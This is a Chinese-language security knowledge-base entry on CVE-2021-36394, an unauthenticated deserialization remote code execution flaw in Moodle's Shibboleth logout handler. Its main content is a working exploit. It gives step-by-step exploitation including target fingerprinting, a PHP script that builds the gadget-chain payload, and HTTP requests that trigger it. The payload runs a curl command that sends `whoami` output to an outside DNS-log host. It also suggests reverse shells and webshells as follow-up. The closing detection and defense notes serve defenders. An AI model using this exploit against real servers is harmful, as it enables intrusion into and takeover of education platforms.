---
id: web-php-deserialization-moodle-shibboleth-session-unserialize-rce
title: Moodle Shibboleth 未授权反序列化 RCE（CVE-2021-36394）：grade report 写 session 文件 + SOAP LogoutNotification 触发
type: scenario
domain: web
path: web/php/deserialization
technique: moodle-shibboleth-session-file-unserialize-rce
tags:
- php
- moodle
- deserialization
- session
- shibboleth
- soap
- rce
- cve
cve:
- CVE-2021-36394
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: 3.11, 3.10 to 3.10.4, 3.9 to 3.9.7 and earlier unsupported versions
verification:
  verified_by: verifier-V876
  verified_at: '2026-11-16T21:14:38+08:00'
  notes: 已对照原文及14图核对：grade report sifirst/silast 写SESSION文件、logout.php SOAP LogoutNotification→logout_file_session→unserializesession 按|分割反序列化、POP链类与序列化串逐项一致；affected_versions按原文精确设置。存疑点(沿用原文未改)：img02 显示 __destruct 异常串中拼接的是 $this->caller，而原文文字称 $key 可控(其PoC仅设key)，原文自身图文不一致；PoC未实测
url: /docs/web/php/deserialization/web-php-deserialization-moodle-shibboleth-session-unserialize-rce/
draft: false
kb_aliases:
- CVE-2021-36394
- Moodle Shibboleth RCE
- Moodle 未授权 RCE
- LogoutNotification 反序列化
- Moodle session 反序列化
- core\lock\lock 链
---

## 一句话结论

Moodle 开启 Shibboleth 认证模块时，未授权攻击者可先通过 `grade/report/grader/index.php` 的 `sifirst/silast` 参数把一个含 `|` 的序列化 payload 写进自己的 session 文件，再向 `auth/shibboleth/logout.php` 发送 SOAP `LogoutNotification`；`logout_file_session()` 会遍历所有 session 文件并反序列化其中数据，从而触发 `core\lock\lock::__destruct → core_availability\tree::__toString → core\dml\recordset_walk::current → call_user_func` 这条 POP 链，以 Web 用户执行任意命令（无回显，需 OOB 验证）。

## 原理

漏洞由「session 文件写入」「Moodle 反序列化链」「反序列化入口」三部分组成：

1. **session 文件写入**：`grade/report/grader/index.php` 用 `optional_param('sifirst', null, PARAM_NOTAGS)` 与 `silast` 接收参数，并把它们写入 `$SESSION->gradereport["filterfirstname-{$context->id}"]`、`["filtersurname-..."]`。`$SESSION` 在 `lib/classes/session/manager.php` 中被赋值为 `$GLOBALS['SESSION']` 的引用，Moodle 默认 `session_file_save_path`/`dataroot/sessions` 文件存储，因此参数值会随会话序列化落到 session 文件。`PARAM_NOTAGS` 只去 HTML 标签，不阻挡序列化字符串与 `|`。
2. **反序列化入口**：`auth/shibboleth/logout.php` 读取 `php://input`，非空时启动 `SoapServer` 并注册 `LogoutNotification`。`LogoutNotification($spsessionid)` 按 `session_handler` 分派，文件存储走 `\auth_shibboleth\helper::logout_file_session($spsessionid)`：打开 session 目录、遍历所有文件、对每个文件的 `$data[0]` 调用 `self::unserializesession()`。该函数用 `/(\w+)\|/` 分割字符串，再对每对的第二部分执行 `unserialize()`——**在比对 `spsessionid` 之前就已经反序列化**，所以 `spsessionid` 传任意值也能命中攻击者自己的 session 文件。
3. **POP 链**：payload 构造为 `aaaaaa|<序列化对象>|bbbbbb`，`\w+` 形式的 `aaaaaa` 作为分割键，使 `<序列化对象>` 落在 `unserialize()` 的输入位置（尾部 `bbbbbb` 只是被容忍的多余数据）。链为：
   - `core\lock\lock::__destruct` 把 `$this->key` 拼进异常消息字符串 → 触发其 `__toString`；
   - `core_availability\tree::__toString` 遍历 `$this->children`；
   - `core\dml\recordset_walk::current()` 对 `$this->recordset->current()` 的返回值执行 `call_user_func($this->callback, $record)`；
   - `$this->recordset` 为 `question_attempt_iterator`（实现 Iterator），其 `current()` 从注入的 `quba`（`question_usage_by_activity`）的 `questionattempts` 数组取出字符串命令；
   - 首元素放一个 `core_question_external` 对象，用于在反序列化早期触发 question 组件类加载，使 `question_attempt_iterator` 等默认未加载的类可用。
   将 `callback` 设为 `system`，`record` 设为 `curl http://dnslog/...`，即可无回显执行命令并通过 DNS/HTTP 平台确认。

## 触发条件

- Moodle 版本落在受影响区间（见 frontmatter），且后台**开启 Shibboleth 认证模块**（默认关闭，这是本漏洞的主要限制）。
- Session 使用默认文件存储（`session_file_save_path` 或 `dataroot/sessions`），session 目录对 Web 进程可读。
- 攻击者能访问 `grade/report/grader/index.php` 并写入自己的会话（原文 PoC 以 guest 身份登录；站点禁用 guest 时需要任意登录会话）。
- `auth/shibboleth/logout.php` 可直接访问（无需认证）。

## 利用步骤

1. 定位目标：FOFA `app="moodle"` 等指纹识别 Moodle，确认版本在受影响区间；访问 `/auth/shibboleth/logout.php` 观察 SOAP 相关报错/响应判断 Shibboleth 是否启用。
2. 以 guest（或任意会话）登录，访问 grade report 页面并带上 payload：
   `GET /grade/report/grader/index.php?id=1&sifirst=aaaaaa|<serialized>|bbbbbb&silast=x`
   参数写进 `$SESSION->gradereport`，随会话保存到 session 文件。
3. 用同一会话 Cookie 向 `/auth/shibboleth/logout.php` POST SOAP XML（`Content-Type: text/xml`），`spsessionid` 任意：
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
     <soap:Body><LogoutNotification><spsessionid>xxxx</spsessionid></LogoutNotification></soap:Body>
   </soap:Envelope>
   ```
4. 服务端在遍历 session 文件时反序列化 payload，`system()` 执行命令；由于无回显，用 `curl http://<dnslog>` 或反弹 shell 验证。
5. 命令执行成功后按常规做后续利用（写 webshell、读配置等）。

## PoC

序列化 payload 生成（PHP，节选并整理自原文）：

```php
<?php
namespace core\lock { class lock { public function __construct($k){ $this->key = $k; } } }
namespace core_availability { class tree { public function __construct($c){ $this->children = $c; } } }
namespace core\dml {
    class recordset_walk {
        public function __construct($r){ $this->recordset = $r; $this->callbackextra = null; $this->callback = "system"; }
    }
}
namespace {
    class question_attempt_iterator {
        public function __construct($quba){ $this->slots = array("xxx" => "key"); $this->quba = $quba; }
    }
    class question_usage_by_activity {
        public function __construct($cmd){ $this->questionattempts = array("key" => $cmd); }
    }
    class core_question_external {}
    // 首元素 core_question_external 触发 question 组件类加载
    $arr = array(
        new core_question_external(),
        new core\lock\lock(new core_availability\tree(
            new core\dml\recordset_walk(new question_attempt_iterator(
                new question_usage_by_activity("curl http://dnslog.example.com/`whoami`")
            ))
        ))
    );
    echo serialize($arr);
}
```

```http
GET /grade/report/grader/index.php?id=1&sifirst=aaaaaa|<serialized>|bbbbbb&silast=1 HTTP/1.1
Host: target
Cookie: MoodleSession=<guest 或任意会话>

POST /auth/shibboleth/logout.php HTTP/1.1
Host: target
Content-Type: text/xml

<?xml version="1.0" encoding="UTF-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>
<LogoutNotification><spsessionid>xxxx</spsessionid></LogoutNotification></soap:Body></soap:Envelope>
```

说明：原文用 Docker 环境（3.11.0）加 `moodle_rce.py`（get login token → login by guest → write payload to session → start to unserialize session）复现，DNSLog 平台收到 curl 请求；payload 中 `|` 前后的前缀/后缀需为 `\w` 字符且序列化串内部不能出现 `\w+|` 片段，否则会被 `unserializesession()` 的 `/(\w+)\|/` 切坏。未在本机复跑。

## 变体与关联

- **session 存储方式**：数据库存储走 `logout_db_session()`，与文件读取路径不同，不适用本链；若 `session_file_save_path` 指向自定义目录仍按同一逻辑遍历。
- **类加载中介**：`core_question_external` 只是触发 question 组件自动加载的其中一种选择；其他能带动所需类加载的类亦可替换。
- **同组件其他 RCE**：Moodle TinyMCE spellchecker aspell 路径参数注入见 [[web-php-rce-moodle-tinymce-spellchecker-aspell-path-rce]]。
- **同类 POP 结构**：`__destruct → __toString → Iterator::current → call_user_func` 的通用链见 [[web-php-deserialization-destruct-tostring-get-invoke-call-user-func]]。
- **边界**：Shibboleth 模块未开启时入口不可用；session 目录不可读或 session 序列化被加密/签名时链断；`disable_functions` 禁用 `system` 需换其他回调函数。

## 检测与防御

- **检测**：`/auth/shibboleth/logout.php` 出现外部 SOAP 请求（尤其 `LogoutNotification`）；grade report 请求参数出现 `sifirst/silast` 携带 `|` 与 `O:` 序列化特征；session 文件中出现对象序列化数据；Web 用户发起 `curl`/DNS 外连。
- **防御**：升级到官方修复版本（CVE-2021-36394）；不使用 Shibboleth 时关闭该认证插件；为 `unserializesession()`/session 数据增加签名或使用非对象序列化格式；限制 `sifirst/silast` 字符集；session 目录移出 Web 可读范围并最小权限。
